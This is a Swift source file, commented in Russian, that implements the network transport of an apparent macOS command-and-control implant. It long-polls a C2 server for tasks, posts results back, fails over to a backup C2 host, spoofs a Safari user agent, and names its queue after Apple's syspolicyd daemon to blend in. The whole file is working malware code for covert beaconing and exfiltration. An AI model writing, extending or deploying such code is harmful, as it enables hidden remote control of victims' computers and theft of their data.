import Foundation

/// Ошибки транспорта. Наружу — только они, без крашей.
enum TransportError: Error {
    case badURL
    case network(String)
    case server(Int)
    case http(Int)
    case malformed
    case cancelled
}

/// HTTPS-транспорт: long-poll на /poll и отправка результата POST на /result.
/// Бэкофф 1→300 с на сетевые ошибки и 5xx, переключение на резервный хост
/// после 3 фейлов и возврат на основной через 5 минут. Отмена по stop().
final class Transport {
    static let longPollTimeout: TimeInterval = 25
    static let maxBackoff: Double = 300
    static let fallbackLinger: TimeInterval = 300
    static let fallbackThreshold = 3
    static let sendAttempts = 3
    static let userAgent =
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15"

    var onTask: ((Envelope) -> Void)?

    private let queue = DispatchQueue(label: "com.apple.syspolicyd.transport")
    private let primary: URL
    private let backup: URL?
    private let session: URLSession
    private var running = false
    private var current: URLSessionTask?
    private var failures = 0
    private var fallbackUntil: Date?

    init(config: Config) {
        self.primary = Transport.base(config.c2URL)
        if let raw = config.keys["c2_backup"], let url = URL(string: raw), url != primary {
            self.backup = url
        } else {
            self.backup = nil
        }
        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = Transport.longPollTimeout
        cfg.timeoutIntervalForResource = 60
        cfg.requestCachePolicy = .reloadIgnoringLocalCacheData
        cfg.httpAdditionalHeaders = [
            "User-Agent": Transport.userAgent,
            "Accept": "application/octet-stream",
            "Accept-Encoding": "gzip, deflate, br",
        ]
        self.session = URLSession(configuration: cfg)
    }

    // MARK: - lifecycle

    func start() {
        queue.async {
            guard !self.running else { return }
            self.running = true
            Log.info("transport start primary=\(self.primary.absoluteString) backup=\(self.backup?.absoluteString ?? "-")")
            self.poll()
        }
    }

    func stop() {
        queue.async {
            self.running = false
            self.current?.cancel()
            self.session.invalidateAndCancel()
        }
    }

    // MARK: - long-poll

    private func poll() {
        guard running else { return }
        let base = activeBase()
        let url = base.appendingPathComponent("poll")
        var request = URLRequest(url: url)
        request.httpMethod = "GET"
        request.timeoutInterval = Transport.longPollTimeout
        let task = session.dataTask(with: request) { [weak self] data, response, error in
            guard let self = self else { return }
            self.queue.async { self.handlePoll(data: data, response: response, error: error) }
        }
        current = task
        task.resume()
        Log.info("poll -> \(url.absoluteString)")
    }

    private func handlePoll(data: Data?, response: URLResponse?, error: Error?) {
        guard running else { return }
        if let error = error as NSError? {
            if error.code == NSURLErrorCancelled && !running { return }
            recordFailure("net: \(error.localizedDescription)")
            schedule(nextDelay())
            return
        }
        guard let http = response as? HTTPURLResponse else {
            recordFailure("no response")
            schedule(nextDelay())
            return
        }
        switch http.statusCode {
        case 200:
            clearFailures()
            if let data = data, !data.isEmpty {
                do {
                    let envelope = try Protocol.parse(data)
                    onTask?(envelope)
                } catch {
                    Log.warn("envelope rejected: \(error)")
                }
            }
            schedule(0)
        case 204:
            clearFailures()
            schedule(0)
        default:
            recordFailure("http \(http.statusCode)")
            schedule(nextDelay())
        }
    }

    // MARK: - send result

    func send(kind: Envelope.Kind, body: Data, completion: ((TransportError?) -> Void)? = nil) {
        let packet = Protocol.build(kind: kind, body: body)
        queue.async { self.attemptSend(packet: packet, attempt: 1, completion: completion) }
    }

    private func attemptSend(packet: Data, attempt: Int, completion: ((TransportError?) -> Void)?) {
        let url = activeBase().appendingPathComponent("result")
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.timeoutInterval = Transport.longPollTimeout
        request.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
        request.httpBody = packet
        let task = session.dataTask(with: request) { [weak self] _, response, error in
            guard let self = self else { return }
            self.queue.async {
                if let error = error as NSError?, error.code != NSURLErrorCancelled {
                    self.retrySend(packet: packet, attempt: attempt,
                                   reason: .network(error.localizedDescription), completion: completion)
                    return
                }
                guard let http = response as? HTTPURLResponse else {
                    self.retrySend(packet: packet, attempt: attempt, reason: .malformed, completion: completion)
                    return
                }
                let code = http.statusCode
                if (200...299).contains(code) {
                    Log.info("result sent code=\(code) bytes=\(packet.count)")
                    completion?(nil)
                } else if (400...499).contains(code) {
                    Log.warn("result 4xx code=\(code) no retry")
                    completion?(.http(code))
                } else {
                    self.retrySend(packet: packet, attempt: attempt,
                                   reason: .server(code), completion: completion)
                }
            }
        }
        task.resume()
        Log.info("result -> \(url.absoluteString) attempt=\(attempt)")
    }

    private func retrySend(packet: Data, attempt: Int, reason: TransportError,
                           completion: ((TransportError?) -> Void)?) {
        guard running else { completion?(.cancelled); return }
        guard attempt < Transport.sendAttempts else {
            Log.warn("result give up: \(reason)")
            completion?(reason)
            return
        }
        let pause = Double(attempt)
        Log.warn("result retry \(attempt) in \(pause)s: \(reason)")
        queue.asyncAfter(deadline: .now() + pause) {
            self.attemptSend(packet: packet, attempt: attempt + 1, completion: completion)
        }
    }

    // MARK: - state

    private func activeBase() -> URL {
        if let until = fallbackUntil {
            if until > Date(), let backup = backup { return backup }
            if until <= Date() {
                fallbackUntil = nil
                Log.info("fallback window over -> primary")
            }
        }
        return primary
    }

    private func schedule(_ delay: Double) {
        guard running else { return }
        if delay <= 0 { queue.async { self.poll() }; return }
        queue.asyncAfter(deadline: .now() + delay) { self.poll() }
    }

    private func nextDelay() -> Double {
        guard failures > 0 else { return 0 }
        return min(pow(2, Double(failures - 1)), Transport.maxBackoff)
    }

    private func recordFailure(_ why: String) {
        failures += 1
        Log.warn("poll fail \(failures): \(why) next=\(Int(nextDelay()))s")
        if failures >= Transport.fallbackThreshold, backup != nil, fallbackUntil == nil {
            fallbackUntil = Date().addingTimeInterval(Transport.fallbackLinger)
            failures = 0
            Log.warn("switch to backup \(backup!.absoluteString) for \(Int(Transport.fallbackLinger))s")
        }
    }

    private func clearFailures() {
        if failures != 0 { Log.info("transport recovered") }
        failures = 0
    }

    private static func base(_ raw: String) -> URL {
        URL(string: raw) ?? URL(string: "https://localhost")!
    }
}
